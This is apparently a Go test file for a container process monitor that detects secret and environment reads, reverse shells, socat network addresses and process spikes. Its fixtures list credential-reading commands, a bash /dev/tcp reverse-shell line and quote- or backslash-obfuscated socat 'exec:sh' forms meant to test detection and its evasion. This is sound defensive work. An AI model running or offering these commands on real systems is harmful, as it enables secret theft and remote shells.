package monitor

import (
	"context"
	"os"
	"os/exec"
	"reflect"
	"strings"
	"testing"
	"time"
)

func TestCheckEnvAccess(t *testing.T) {
	tests := []struct {
		name     string
		command  string
		expected bool
	}{
		// Existing patterns - exact env commands
		{"env command", "env", true},
		{"env with args", "env VAR=val command", true},
		{"printenv", "printenv", true},
		{"printenv with arg", "printenv HOME", true},
		{"set command", "set", true},
		{"export command", "export FOO=bar", true},

		// Existing patterns - grep with secret keywords
		{"grep api key", "grep -r API_KEY /workspace", true},
		{"grep password", "grep -i password .env", true},
		{"grep secret", "grep -r secret /workspace", true},
		{"grep token", "grep token config.yml", true},

		// Existing patterns - /proc/*/environ
		{"cat proc environ", "cat /proc/1/environ", true},
		{"cat proc self environ", "cat /proc/self/environ", true},

		// New patterns - expanded secret keywords
		{"grep credential", "grep credential config.yaml", true},
		{"grep auth", "grep auth_token .env", true},
		{"awk with secret keyword", "awk '/password/' .env", true},
		{"sed with token keyword", "sed -n '/token/p' config.yml", true},

		// New patterns - language-specific environ access
		{"python os.environ", "python3 -c 'import os; print(os.environ)'", true},
		{"python os.getenv", "python -c 'import os; os.getenv(\"SECRET\")'", true},
		{"node process.env", "node -e 'console.log(process.env)'", true},
		{"ruby ENV", "ruby -e 'puts ENV[\"SECRET\"]'", true},
		{"awk ENVIRON", "awk 'BEGIN{for(k in ENVIRON) print k, ENVIRON[k]}'", true},

		// New patterns - binary tools on /proc environ
		{"strings proc environ", "strings /proc/1/environ", true},
		{"xxd proc environ", "xxd /proc/1/environ", true},
		{"hexdump proc environ", "hexdump /proc/self/environ", true},
		{"xargs proc environ", "xargs -0 -a /proc/1/environ", true},
		{"xargs proc path", "xargs -0 < /proc/1/environ", true},

		// Negatives - should NOT match
		{"normal grep", "grep -r TODO /workspace", false},
		{"normal python", "python3 script.py", false},
		{"normal node", "node server.js", false},
		{"normal awk", "awk '{print $1}' file.txt", false},
		{"cat normal file", "cat /etc/hosts", false},
		{"sleep command", "sleep 30", false},
		{"ls command", "ls -la", false},
		{"environment in path", "/opt/environment/bin/run", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := checkEnvAccess(tt.command)
			if got != tt.expected {
				t.Errorf("checkEnvAccess(%q) = %v, want %v", tt.command, got, tt.expected)
			}
		})
	}
}

func TestParseStatusFields(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		wantName string
		wantPPID int
		wantUID  int
	}{
		{
			name:     "typical process",
			input:    "Name:\tbash\nPid:\t42\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n",
			wantName: "bash", wantPPID: 1, wantUID: 1000,
		},
		{
			name:     "root process",
			input:    "Name:\tinit\nPPid:\t0\nUid:\t0\t0\t0\t0\n",
			wantName: "init", wantPPID: 0, wantUID: 0,
		},
		{
			name:     "missing fields",
			input:    "Name:\tsleep\n",
			wantName: "sleep", wantPPID: 0, wantUID: 0,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			gotName, gotPPID, gotUID, _ := parseStatusFields(tt.input)
			if gotName != tt.wantName {
				t.Errorf("name: got %q want %q", gotName, tt.wantName)
			}
			if gotPPID != tt.wantPPID {
				t.Errorf("ppid: got %d want %d", gotPPID, tt.wantPPID)
			}
			if gotUID != tt.wantUID {
				t.Errorf("uid: got %d want %d", gotUID, tt.wantUID)
			}
		})
	}
}

func TestSplitCmdline(t *testing.T) {
	tests := []struct {
		name  string
		input []byte
		want  []string
	}{
		{
			name:  "simple command",
			input: []byte("bash\x00"),
			want:  []string{"bash"},
		},
		{
			name:  "command with args",
			input: []byte("python3\x00-c\x00import os\x00"),
			want:  []string{"python3", "-c", "import os"},
		},
		{
			name:  "no trailing null",
			input: []byte("sleep\x0030"),
			want:  []string{"sleep", "30"},
		},
		{
			name:  "empty",
			input: []byte("\x00"),
			want:  nil,
		},
		{
			name:  "empty argument in the middle",
			input: []byte("sh\x00-c\x00\x00x\x00"),
			want:  []string{"sh", "-c", "", "x"},
		},
		{
			name:  "empty first word",
			input: []byte("\x00tcp:h:p\x00exec:sh\x00"),
			want:  []string{"", "tcp:h:p", "exec:sh"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := splitCmdline(tt.input)
			if !reflect.DeepEqual(got, tt.want) {
				t.Errorf("splitCmdline(%q) = %q, want %q", tt.input, got, tt.want)
			}
		})
	}
}

func TestParseStatusFields_TabAndSpaceDelimited(t *testing.T) {
	// /proc/<pid>/status uses a tab between key and value, but be robust.
	input := "Name:   nginx\nPPid:   7\nUid:    33  33  33  33\n"
	name, ppid, uid, _ := parseStatusFields(input)
	if name != "nginx" {
		t.Errorf("name: got %q want %q", name, "nginx")
	}
	if ppid != 7 {
		t.Errorf("ppid: got %d want 7", ppid)
	}
	if uid != 33 {
		t.Errorf("uid: got %d want 33", uid)
	}
}

func TestSplitCmdline_KernelThread(t *testing.T) {
	// Kernel threads have empty cmdline; fall back to Name from status.
	// splitCmdline returns nil for empty input; caller uses Name as fallback.
	got := splitCmdline([]byte{})
	if len(got) != 0 {
		t.Errorf("expected no words for kernel thread, got %q", got)
	}
}

func TestDetectProcessSpawnRate(t *testing.T) {
	tests := []struct {
		name      string
		current   int
		previous  int
		threshold int
		wantNil   bool
		wantDelta int
		wantCount int
	}{
		{"delta below threshold", 60, 50, 20, true, 0, 0},
		{"delta at threshold", 70, 50, 20, true, 0, 0},
		{"delta one above threshold", 71, 50, 20, false, 21, 71},
		{"large burst", 200, 10, 20, false, 190, 200},
		{"threshold zero disables", 9999, 0, 0, true, 0, 0},
		{"first poll skipped (previous -1)", 100, -1, 10, true, 0, 0},
		{"processes exited (negative delta)", 40, 60, 20, true, 0, 0},
		{"baseline zero", 25, 0, 20, false, 25, 25},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := DetectProcessSpawnRate(tt.current, tt.previous, tt.threshold)
			if tt.wantNil {
				if got != nil {
					t.Errorf("expected nil, got %+v", got)
				}
				return
			}
			if got == nil {
				t.Fatal("expected non-nil threat, got nil")
			}
			if got.Delta != tt.wantDelta {
				t.Errorf("Delta: got %d want %d", got.Delta, tt.wantDelta)
			}
			if got.Count != tt.wantCount {
				t.Errorf("Count: got %d want %d", got.Count, tt.wantCount)
			}
			if got.Threshold != tt.threshold {
				t.Errorf("Threshold: got %d want %d", got.Threshold, tt.threshold)
			}
		})
	}
}

func TestDetectProcessCountSpike(t *testing.T) {
	makeStats := func(count int) ProcessStats {
		procs := make([]Process, count)
		for i := range procs {
			procs[i] = Process{PID: i + 1, Command: "sh"}
		}
		return ProcessStats{Available: true, TotalCount: count, Processes: procs}
	}

	tests := []struct {
		name      string
		stats     ProcessStats
		threshold int
		wantNil   bool
		wantCount int
	}{
		{"below threshold", makeStats(50), 100, true, 0},
		{"at threshold", makeStats(100), 100, true, 0},
		{"one above threshold", makeStats(101), 100, false, 101},
		{"far above threshold", makeStats(500), 100, false, 500},
		{"threshold zero disables check", makeStats(9999), 0, true, 0},
		{"unavailable stats skipped", ProcessStats{Available: false, TotalCount: 9999}, 100, true, 0},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := DetectProcessCountSpike(tt.stats, tt.threshold)
			if tt.wantNil {
				if got != nil {
					t.Errorf("expected nil, got %+v", got)
				}
				return
			}
			if got == nil {
				t.Fatal("expected non-nil threat, got nil")
			}
			if got.Count != tt.wantCount {
				t.Errorf("Count: got %d want %d", got.Count, tt.wantCount)
			}
			if got.Threshold != tt.threshold {
				t.Errorf("Threshold: got %d want %d", got.Threshold, tt.threshold)
			}
		})
	}
}

// isLoopbackHost accepts only exact loopback/unspecified addresses: names
// that merely look numeric (127.0.0.256, 127.) are resolved as hostnames and
// can point anywhere.
func TestIsLoopbackHost(t *testing.T) {
	for host, want := range map[string]bool{
		"localhost": true, "localhost.": true, "127.0.0.1": true, "127.1": true,
		"127.0.1": true, "0": true, "0.0": true, "0.0.0.0": true, "0x7f.1": true,
		"0177.0.0.1": true, "::1": true, "[::1]": true,
		"127.0.0.256": false, "127.": false, "127..1": false, "128.0.0.1": false,
		"127.0.0.1.evil.com": false, "localhost.evil.com": false, "08": false,
		"0b1111111.1": false, "1_27.0.0.1": false, "0o177.1": false, "": false,
		"10.0.0.1": false,
	} {
		if got := isLoopbackHost(host); got != want {
			t.Errorf("isLoopbackHost(%q) = %v, want %v", host, got, want)
		}
	}
}

// isStrictLoopbackHost names this machine alone: unlike isLoopbackHost the
// unspecified addresses (0.0.0.0, ::, 0) are not loopback, because a
// listener bound to one answers on every interface and can reach an
// attacker.
func TestIsStrictLoopbackHost(t *testing.T) {
	for host, want := range map[string]bool{
		"localhost": true, "localhost.": true, "127.0.0.1": true, "127.1": true,
		"127.0.1": true, "127.255.255.254": true, "0x7f.1": true,
		"0177.0.0.1": true, "::1": true, "[::1]": true,
		"0": false, "0.0": false, "0.0.0.0": false, "::": false,
		"127.0.0.256": false, "127.": false, "127..1": false, "128.0.0.1": false,
		"127.0.0.1.evil.com": false, "localhost.evil.com": false, "": false,
		"10.0.0.1": false,
	} {
		if got := isStrictLoopbackHost(host); got != want {
			t.Errorf("isStrictLoopbackHost(%q) = %v, want %v", host, got, want)
		}
	}
}

// socatNetAddrRe recognizes socat address forms (including -L/-RECVFROM
// aliases, service-name ports and quote pairs anywhere in the host or the
// port) but not look-alike words, URLs, mismatched quote pairs or a quoted ':'.
func TestSocatNetAddrRe(t *testing.T) {
	for in, want := range map[string]bool{
		"x tcp:example.com:443":       true,
		"x tcp4-connect:h:http":       true,
		"x tcp-l:4444":                true,
		"x tcp-listen:4444,fork":      true,
		"x udp-recvfrom:53":           true,
		"x openssl-listen:4443":       true,
		"x ssl-l:4443":                true,
		"x tcp6:[2001:db8::1]:443":    true,
		`x tcp:"10.0.0.1":4444`:       true,
		`x tcp:'10.0.0.1':4444`:       true,
		`x tcp:10.0.0.1:"4444"`:       true,
		`x tcp:"10.0.0.1":"4444"`:     true,
		`x tcp:"[2001:db8::1]":443`:   true,
		`x tcp-listen:"4444"`:         true,
		`x tcp:127."0.0".1:4455`:      true,
		`x tcp:"127.0.0."1:4455`:      true,
		`x tcp:""127.0.0.1:4455`:      true,
		`x tcp:127.0.0.1"":4455`:      true,
		`x tcp:"127"'.0.0.1':4455`:    true,
		`x tcp:"evil"x.com:4455`:      true,
		`x tcp:127.0.0.1:"44"55`:      true,
		`x tcp:127.0.0.1:44"55"`:      true,
		`x tcp-listen:"44"55`:         true,
		`x tcp6:"[::1]":4455`:         true,
		`x tcp6:'[2001:db8::1]':4455`: true,
		`x tcp6:""[::1]:4455`:         true,
		`x tcp6:[::1]"":4455`:         true,
		`x tcp6:''[2001:db8::1]:4455`: true,
		`x tcp6:[2001:db8::1]"":4455`: true,
		`x tcp:127.0.0.1:""4455`:      true,
		`x tcp-l:""4455`:              true,
		// socat's number parser reads a numeric port past whitespace and a
		// single '+' (probed with socat 1.8.1.1); it refuses them before a
		// service name or a second '+'.
		`x tcp:10.0.0.1:+4455`:        true,
		`x tcp:10.0.0.1: 4455`:        true,
		`x tcp:10.0.0.1:  +4455`:      true,
		"x tcp:10.0.0.1:\r4455":       true,
		"x tcp:10.0.0.1:\v4455":       true,
		"x tcp:10.0.0.1:\"\r4455\"":   true,
		`x tcp-listen:+4455`:          true,
		`x tcp-listen: 4455`:          true,
		"x tcp-listen:\r4455":         true,
		"x tcp-listen:\" 4455\"":      true,
		"x tcp-listen:' +4455'":       true,
		"x tcp-listen:'+4455'":        true,
		"x tcp-listen:\"+4455\"":      true,
		"x tcp:10.0.0.1:'+4455'":      true,
		"x tcp:10.0.0.1:\"+4455\"":    true,
		`x tcp:10.0.0.1:+ 4455`:       false,
		`x tcp:10.0.0.1:++4455`:       false,
		"x tcp-listen:++4455":         false,
		`x tcp:10.0.0.1: http`:        false,
		`x tcp:10.0.0.1:+http`:        false,
		`x tcp6:"["::1]:4455`:         false,
		`x tcp:"10.0.0.1':4444`:       false,
		`x tcp:'10.0.0.1":4444`:       false,
		`x tcp:"10.0.0.1:4444`:        false,
		`x tcp:"127.0.0.1:4455"`:      false,
		`x tcp:"127.0.0.1:4455":8080`: false,
		`x tcp:"a b":4444`:            false,
		`echo "tcp:" "10.0.0.1:4444"`: false,
		"tcpsocket: port: 8080":       false,
		`rg "tcp:|exec:" src/`:        false,
		"value: tcp://docker:2375":    false,
		"see tcp: notes":              false,
	} {
		if got := socatNetAddrRe.MatchString(in); got != want {
			t.Errorf("socatNetAddrRe(%q) = %v, want %v", in, got, want)
		}
	}
}

// TestStripSocatEscapes checks the matched-pair and backslash rules: a matched
// pair of either quote char is dropped, an unmatched one stays so a mismatched
// pair survives, and a backslash drops itself while keeping the byte behind
// it. The strip drops every backslash on purpose: socat decodes \t to a TAB,
// but the line is read lower-cased, where \t cannot be told from the working
// \T, so sys\tem: strips to system:sh as an accepted over-match.
func TestStripSocatEscapes(t *testing.T) {
	for in, want := range map[string]string{
		`tcp:10.0.0.1:4444`:     `tcp:10.0.0.1:4444`,
		`"tcp":10.0.0.1:4444`:   `tcp:10.0.0.1:4444`,
		`t"cp":10.0.0.1:4444`:   `tcp:10.0.0.1:4444`,
		`'tcp':h:p`:             `tcp:h:p`,
		`"exec":sh`:             `exec:sh`,
		`e"xec":sh`:             `exec:sh`,
		`tcp:"10.0.0.1":"4444"`: `tcp:10.0.0.1:4444`,
		`tcp:"10.0.0.1':4444`:   `tcp:"10.0.0.1':4444`,
		`no quotes here`:        `no quotes here`,
		`t\cp:10.0.0.1:4444`:    `tcp:10.0.0.1:4444`,
		`e\xec:sh`:              `exec:sh`,
		`sys\tem:sh`:            `system:sh`,
		`u\dp:1.2.3.4:53`:       `udp:1.2.3.4:53`,
		`tcp:10.0.0.\1:4444`:    `tcp:10.0.0.1:4444`,
		`tcp:127.0.0.1:\4455`:   `tcp:127.0.0.1:4455`,
		`tcp:10.0.0.1:4\444`:    `tcp:10.0.0.1:4444`,
		`tcp:10.0.0.1:\\4444`:   `tcp:10.0.0.1:\4444`,
		`t\\cp:10.0.0.1:4444`:   `t\cp:10.0.0.1:4444`,
		`t\"cp\":h:p`:           `t"cp":h:p`,
	} {
		if got := stripSocatEscapes(in); got != want {
			t.Errorf("stripSocatEscapes(%q) = %q, want %q", in, got, want)
		}
	}
}

// TestStripSocatEscapesWords checks a quote in one word does not pair with a
// quote in another: each word is stripped on its own, so a stray quote in argv0
// or an option value leaves the address word intact for the pattern.
func TestStripSocatEscapesWords(t *testing.T) {
	for in, want := range map[string]string{
		`x "tcp":h:p "exec":sh`:  `x tcp:h:p exec:sh`,
		`x -lpa"b "tcp":h:p sys`: `x -lpa"b tcp:h:p sys`,
		`/tmp/x" tcp:h:p "e":sh`: `/tmp/x" tcp:h:p e:sh`,
		`x 'tcp':h:p e'xec':sh`:  `x tcp:h:p exec:sh`,
		`no quotes at all`:       `no quotes at all`,
		`x t\cp:h:p e\xec:sh`:    `x tcp:h:p exec:sh`,
	} {
		if got := stripSocatEscapesWords(in); got != want {
			t.Errorf("stripSocatEscapesWords(%q) = %q, want %q", in, got, want)
		}
	}
}

// looksLikeSocat reads the address with socat's quote pairs stripped per word,
// so a quoted net keyword marks a renamed socat; a quote in another word does
// not hide the address; a non-socat keyword does not mark one.
func TestLooksLikeSocatQuotedKeyword(t *testing.T) {
	for in, want := range map[string]bool{
		`x "tcp":10.0.0.1:4444 exec:sh`:  true,
		`x t"cp":10.0.0.1:4444 exec:sh`:  true,
		`x "udp":1.2.3.4:53 exec:sh`:     true,
		`x "openssl":evil:443 system:sh`: true,
		`x "tcp-listen":4444 exec:sh`:    true,
		`x tcp:"10.0.0.1":4444 exec:sh`:  true,
		`x -lpa"b "tcp":10.0.0.1:4444`:   true,
		`x "tcpSocket":10.0.0.1:4444`:    false,
		`x "tcp":notes`:                  false,
		`rg "tcp:|exec:" src/`:           false,
	} {
		if got := looksLikeSocat(strings.ToLower(in)); got != want {
			t.Errorf("looksLikeSocat(%q) = %v, want %v", in, got, want)
		}
	}
}

// isShellProcess must not rely on argv[0] alone: the process sets argv[0]
// itself, while Name (/proc/<pid>/status, from the executable) comes from the
// kernel. Login shells ("-bash") and leading whitespace are normalized.
func TestIsShellProcess(t *testing.T) {
	for _, tc := range []struct {
		proc Process
		want bool
	}{
		{Process{Command: "bash -c true", Name: "bash"}, true},
		{Process{Command: "/usr/bin/bash -c true"}, true},
		{Process{Command: "-bash"}, true},
		{Process{Command: "   sh -c true"}, true},
		{Process{Command: "something-else -c true", Name: "bash"}, true},
		{Process{Command: "git commit -m x", Name: "git"}, false},
		{Process{Command: "grep -rn x docs", Name: "grep"}, false},
		{Process{Command: "python3 -c x", Name: "python3"}, false},
	} {
		if got := isShellProcess(tc.proc, strings.ToLower(tc.proc.Command)); got != tc.want {
			t.Errorf("isShellProcess(%+v) = %v, want %v", tc.proc, got, tc.want)
		}
	}
}

// A shell whose argv[0] doesn't name a shell is still recognized as one from
// its kernel process name (review of #859).
func TestDetectReverseShells_ShellRecognizedByKernelName(t *testing.T) {
	cmd := `worker exec 3<>/dev/tcp/10.0.0.1/4444`
	if n := len(DetectReverseShells([]Process{{PID: 1, User: "1000", Command: cmd, Name: "bash"}})); n != 1 {
		t.Errorf("shell identified by its kernel name should be checked, got %d threats", n)
	}
	if n := len(DetectReverseShells([]Process{{PID: 1, User: "1000", Command: cmd, Name: "worker"}})); n != 0 {
		t.Errorf("a non-shell process should not be checked for /dev/tcp, got %d threats", n)
	}
}

// The host-side collector records the kernel process name.
func TestReadProcessFromProc_RecordsName(t *testing.T) {
	p, err := readProcessFromProc(os.Getpid())
	if err != nil {
		t.Skipf("no /proc: %v", err)
	}
	if p.Name == "" {
		t.Error("Name should be filled from /proc/<pid>/status")
	}
}

// The collector records argv with its word boundaries: a word carrying spaces
// must not be split, and Command must stay the space-joined form.
func TestReadProcessFromProc_RecordsArgv(t *testing.T) {
	cmd := exec.Command("sh", "-c", "sleep 30", "x; y")
	if err := cmd.Start(); err != nil {
		t.Skipf("cannot start a process: %v", err)
	}
	t.Cleanup(func() {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
	})
	// A child just started can still be inside execve, where
	// /proc/<pid>/cmdline reads empty; poll until argv appears.
	var p Process
	deadline := time.Now().Add(5 * time.Second)
	for {
		var err error
		p, err = readProcessFromProc(cmd.Process.Pid)
		if err != nil {
			t.Skipf("no /proc: %v", err)
		}
		if len(p.Argv) > 0 || time.Now().After(deadline) {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	want := []string{"sh", "-c", "sleep 30", "x; y"}
	if !reflect.DeepEqual(p.Argv, want) {
		t.Errorf("Argv = %q, want %q", p.Argv, want)
	}
	if p.Command != "sh -c sleep 30 x; y" {
		t.Errorf("Command = %q, want %q", p.Command, "sh -c sleep 30 x; y")
	}
}

func TestParseStatusFields_NSpid(t *testing.T) {
	cases := map[string]int{
		"Name:\tsh\nNSpid:\t4321\t7\n":     7,
		"Name:\tsh\nNSpid:\t4321\t7\t1\n":  7, // nested PID namespace below the container
		"Name:\tsh\nNSpid:\t4321\n":        0, // host process
		"Name:\tsh\nPPid:\t1\nUid:\t0 0\n": 0,
	}
	for status, want := range cases {
		if _, _, _, got := parseStatusFields(status); got != want {
			t.Errorf("parseStatusFields(%q) nsPID = %d, want %d", status, got, want)
		}
	}
}

// TestCollectProcessStatsUsesTheFdsOnlyScan: the standalone process read has no
// network collector to share its scan with, so the exec must stop after the fd
// protocols instead of walking the container's hidden namespaces.
func TestCollectProcessStatsUsesTheFdsOnlyScan(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root reads a mode-000 directory")
	}
	fakeHiddenNetnsCgroup(t)
	fakeDeniedFDs(t, procRoot, 40, 7)
	var modes []bool
	oldScan := readContainerScan
	t.Cleanup(func() { readContainerScan = oldScan })
	readContainerScan = func(_ context.Context, _ string, fdsOnly bool) (string, error) {
		modes = append(modes, fdsOnly)
		return "== fds\n/proc/7/fd/0 TCP\n", nil
	}
	oldWalk := collectProcessesViaHostProc
	t.Cleanup(func() { collectProcessesViaHostProc = oldWalk })
	collectProcessesViaHostProc = func(context.Context, string) ([]Process, error) {
		return []Process{{PID: 40, Name: "sh", Command: "sh"}}, nil
	}

	if _, err := CollectProcessStats(t.Context(), "c1"); err != nil {
		t.Fatal(err)
	}
	if len(modes) != 1 || !modes[0] {
		t.Errorf("scan ran with fdsOnly %v, want one run with it set", modes)
	}
}
